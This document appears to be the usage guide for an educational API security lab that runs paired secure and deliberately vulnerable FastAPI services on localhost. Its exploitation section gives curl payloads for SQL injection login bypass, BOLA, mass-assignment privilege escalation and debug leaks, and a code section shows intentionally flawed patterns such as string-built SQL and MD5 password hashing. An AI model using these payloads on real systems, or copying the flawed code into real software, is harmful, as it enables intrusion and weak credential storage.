# API Security Playground - Usage Guide

This guide provides comprehensive instructions for using the API Security Playground to learn about API security vulnerabilities and their mitigations.

## 🚀 Getting Started

### Quick Setup (5 minutes)

1. **Clone and Setup**
   ```bash
   git clone <repository-url>
   cd API_Security_Playground
   python -m venv venv
   source venv/bin/activate  # On Windows: venv\Scripts\activate
   pip install -r requirements.txt
   ```

2. **Start the Applications**
   ```bash
   # Terminal 1: Secure version
   python -m src.shared.app_factory secure 8000
   
   # Terminal 2: Vulnerable version  
   python -m src.shared.app_factory vulnerable 8001
   ```

3. **Verify Setup**
   ```bash
   curl http://localhost:8000/health  # Should return {"status": "healthy"}
   curl http://localhost:8001/health  # Should return {"status": "healthy"}
   ```

4. **Access Documentation**
   - Secure API: http://localhost:8000/docs
   - Vulnerable API: http://localhost:8001/docs

## 📚 Learning Path

### Level 1: Basic API Operations

Start with understanding normal API operations before exploring vulnerabilities.

#### User Registration & Authentication

```bash
# 1. Register a new user (works the same in both versions)
curl -X POST "http://localhost:8000/secure/auth/register" \
  -H "Content-Type: application/json" \
  -d '{
    "username": "alice",
    "email": "alice@example.com",
    "password": "SecurePass123!",
    "full_name": "Alice Johnson"
  }'

# Expected Response:
{
  "id": 1,
  "username": "alice", 
  "email": "alice@example.com",
  "full_name": "Alice Johnson",
  "is_active": true,
  "created_at": "2025-09-26T..."
}
```

```bash
# 2. Login to get JWT token
curl -X POST "http://localhost:8000/secure/auth/login" \
  -H "Content-Type: application/json" \
  -d '{
    "username": "alice",
    "password": "SecurePass123!"
  }'

# Expected Response:
{
  "access_token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "token_type": "bearer",
  "expires_in": 604800,
  "user": {...}
}
```

```bash
# 3. Access protected endpoint
export TOKEN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."

curl -X GET "http://localhost:8000/secure/users/profile" \
  -H "Authorization: Bearer $TOKEN"

# Expected Response:
{
  "user": {
    "id": 1,
    "username": "alice",
    "email": "alice@example.com",
    "full_name": "Alice Johnson",
    ...
  },
  "profile_complete": true,
  "account_status": {...}
}
```

#### Profile Management

```bash
# Update user profile
curl -X PUT "http://localhost:8000/secure/users/profile" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "full_name": "Alice Smith",
    "bio": "Security researcher and developer",
    "website": "https://alice-security.com"
  }'
```

### Level 2: Security Comparisons

Now compare how the same operations behave differently between secure and vulnerable versions.

#### Password Handling Comparison

```bash
# Check how passwords are stored (both versions)
# Secure version: Uses bcrypt with salt
# Vulnerable version: Uses MD5 (weak hashing)

# After registering, check the database or logs to see the difference
```

#### Authentication Response Comparison

```bash
# Secure version login - filtered response
curl -X POST "http://localhost:8000/secure/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username": "alice", "password": "SecurePass123!"}'

# Vulnerable version login - exposes more data
curl -X POST "http://localhost:8001/vulnerable/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username": "alice", "password": "SecurePass123!"}'
```

#### Profile Data Exposure

```bash
# Secure version - filtered sensitive data
curl -X GET "http://localhost:8000/secure/users/profile" \
  -H "Authorization: Bearer $TOKEN"

# Vulnerable version - exposes sensitive fields
curl -X GET "http://localhost:8001/vulnerable/users/profile" \
  -H "Authorization: Bearer $TOKEN"
```

### Level 3: Exploiting Vulnerabilities

**⚠️ Important**: Only test these on the vulnerable version (port 8001). These attacks will fail on the secure version (port 8000).

#### SQL Injection

```bash
# 1. Basic SQL injection in login
curl -X POST "http://localhost:8001/vulnerable/auth/login" \
  -H "Content-Type: application/json" \
  -d '{
    "username": "admin'\'' OR '\''1'\''='\''1'\'' --",
    "password": "anything"
  }'

# This bypasses authentication in the vulnerable version!
```

```bash  
# 2. Union-based SQL injection (if supported)
curl -X POST "http://localhost:8001/vulnerable/auth/login" \
  -H "Content-Type: application/json" \
  -d '{
    "username": "admin'\'' UNION SELECT 1,2,3,4,5 --",
    "password": "test"
  }'
```

#### Broken Object Level Authorization (BOLA)

```bash
# 1. First, login as regular user to get token
curl -X POST "http://localhost:8001/vulnerable/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username": "alice", "password": "SecurePass123!"}'

export VULN_TOKEN="your_token_here"

# 2. Try to access another user's data (user ID 999)
curl -X GET "http://localhost:8001/vulnerable/users/999" \
  -H "Authorization: Bearer $VULN_TOKEN"

# This works in vulnerable version but is blocked in secure version
```

#### Mass Assignment

```bash
# Try to escalate privileges through profile update
curl -X PUT "http://localhost:8001/vulnerable/users/profile" \
  -H "Authorization: Bearer $VULN_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "full_name": "Alice Hacker",
    "bio": "I am now admin!",
    "is_admin": true,
    "role": "admin"
  }'

# Check if admin privileges were granted
curl -X GET "http://localhost:8001/vulnerable/users/profile" \
  -H "Authorization: Bearer $VULN_TOKEN"
```

#### Information Disclosure

```bash
# Vulnerable version may expose debug information
curl -X GET "http://localhost:8001/vulnerable/debug/info" \
  -H "Authorization: Bearer $VULN_TOKEN"

# Try invalid endpoints to see error details
curl -X GET "http://localhost:8001/vulnerable/users/nonexistent" \
  -H "Authorization: Bearer $VULN_TOKEN"
```

## 🧪 Testing & Validation

### Running Integration Tests

```bash
# Run the complete user flow test
pytest tests/integration/test_user_flow.py::TestUserFlowIntegration::test_complete_user_registration_flow_vulnerable -v

# This test validates:
# 1. User registration
# 2. User login & JWT token generation  
# 3. Profile access with authentication
# 4. Profile updates
# 5. User logout
```

### Manual Validation Checklist

#### ✅ Secure Version Checklist
- [ ] Registration requires strong password
- [ ] Login requires valid credentials (no SQL injection)
- [ ] Profile endpoint requires valid JWT token
- [ ] Profile data filters sensitive information
- [ ] Profile updates validate input fields
- [ ] Admin endpoints require admin role
- [ ] Rate limiting prevents abuse
- [ ] Security headers are present

#### ❌ Vulnerable Version Checklist  
- [ ] SQL injection works in login
- [ ] BOLA allows accessing other users' data
- [ ] Mass assignment allows privilege escalation
- [ ] Sensitive data exposed in responses
- [ ] Debug information leaked in errors
- [ ] No rate limiting
- [ ] Missing security headers

### Security Headers Testing

```bash
# Check security headers in responses
curl -I "http://localhost:8000/secure/users/profile" \
  -H "Authorization: Bearer $TOKEN"

# Should include:
# X-Content-Type-Options: nosniff
# X-Frame-Options: DENY  
# X-XSS-Protection: 1; mode=block
# Strict-Transport-Security: max-age=31536000

# Compare with vulnerable version (fewer/missing headers)
curl -I "http://localhost:8001/vulnerable/users/profile" \
  -H "Authorization: Bearer $VULN_TOKEN"
```

## 🔍 Understanding the Code

### Key Differences Between Versions

#### Authentication Service
```python
# Vulnerable version (src/vulnerable/services/auth_service.py)
def authenticate_user(self, username: str, password: str):
    # Direct SQL query - vulnerable to injection
    query = f"SELECT * FROM users WHERE username = '{username}'"
    
# Secure version (src/secure/services/auth_service.py)  
def authenticate_user(self, username: str, password: str):
    # Parameterized query - safe from injection
    user = session.query(SecureUser).filter(SecureUser.username == username).first()
```

#### Password Hashing
```python
# Vulnerable version
def hash_password(self, password: str) -> str:
    return hashlib.md5(password.encode()).hexdigest()  # Weak MD5

# Secure version
def hash_password(self, password: str) -> str:
    return bcrypt.hashpw(password.encode('utf-8'), bcrypt.gensalt()).decode('utf-8')  # Strong bcrypt
```

#### Data Filtering
```python
# Vulnerable version - exposes everything
def to_dict(self):
    return {field: getattr(self, field) for field in self.__table__.columns.keys()}

# Secure version - filters sensitive data
def to_dict(self, include_sensitive=False):
    safe_fields = ['id', 'username', 'email', 'full_name', 'created_at']
    if include_sensitive:
        safe_fields.extend(['is_admin', 'role'])
    return {field: getattr(self, field) for field in safe_fields}
```

## 🛠️ Development & Customization

### Adding New Vulnerabilities

1. **Create the vulnerable implementation** in `src/vulnerable/`
2. **Create the secure implementation** in `src/secure/`
3. **Add tests** in `tests/` to validate both versions
4. **Update documentation** with examples

### Running in Development Mode

```bash
# With hot reload for development
uvicorn src.secure.main:app --host 0.0.0.0 --port 8000 --reload
uvicorn src.vulnerable.main:app --host 0.0.0.0 --port 8001 --reload
```

### Custom Configuration

Create a `.env` file:
```bash
# Database
DATABASE_URL=sqlite:///./api_security.db
# DATABASE_URL=postgresql://user:pass@localhost/api_security

# JWT
JWT_SECRET_KEY=your-super-secret-key-here
JWT_ALGORITHM=HS256
JWT_EXPIRATION_HOURS=168

# Security
RATE_LIMIT_REQUESTS=100
RATE_LIMIT_WINDOW=60

# Redis (optional)
REDIS_URL=redis://localhost:6379
```

## 🎯 Learning Objectives

After completing this guide, you should understand:

1. **Common API Vulnerabilities**: How they work and why they're dangerous
2. **Secure Coding Practices**: How to implement proper security controls
3. **Authentication & Authorization**: JWT tokens, password hashing, access controls
4. **Input Validation**: Preventing injection attacks and mass assignment
5. **Security Headers**: Protecting against client-side attacks
6. **Rate Limiting**: Preventing abuse and DoS attacks
7. **Error Handling**: Avoiding information disclosure
8. **Logging & Monitoring**: Detecting and responding to security incidents

## 🆘 Troubleshooting

### Common Issues

#### "Module not found" errors
```bash
# Make sure you're in the project root and virtual environment is activated
pwd  # Should show /path/to/API_Security_Playground
which python  # Should show venv/bin/python
```

#### Database connection errors
```bash
# Check if database file exists and is writable
ls -la api_security.db
# Or check PostgreSQL connection if using
```

#### Port already in use
```bash
# Kill existing processes
pkill -f "python -m src.shared.app_factory"
# Or use different ports
python -m src.shared.app_factory secure 8002
```

#### JWT token expired
```bash
# Login again to get fresh token
curl -X POST "http://localhost:8000/secure/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username": "alice", "password": "SecurePass123!"}'
```

### Getting Help

1. Check the logs for detailed error messages
2. Refer to the API documentation at `/docs` endpoints
3. Run the test suite to validate your setup
4. Check the [GitHub Issues](https://github.com/yourusername/API_Security_Playground/issues) page

## 📖 Additional Resources

- [OWASP API Security Top 10](https://owasp.org/www-project-api-security/)
- [FastAPI Documentation](https://fastapi.tiangolo.com/)
- [JWT.io](https://jwt.io/) - JWT token decoder
- [SQLAlchemy Documentation](https://docs.sqlalchemy.org/)
- [pytest Documentation](https://docs.pytest.org/)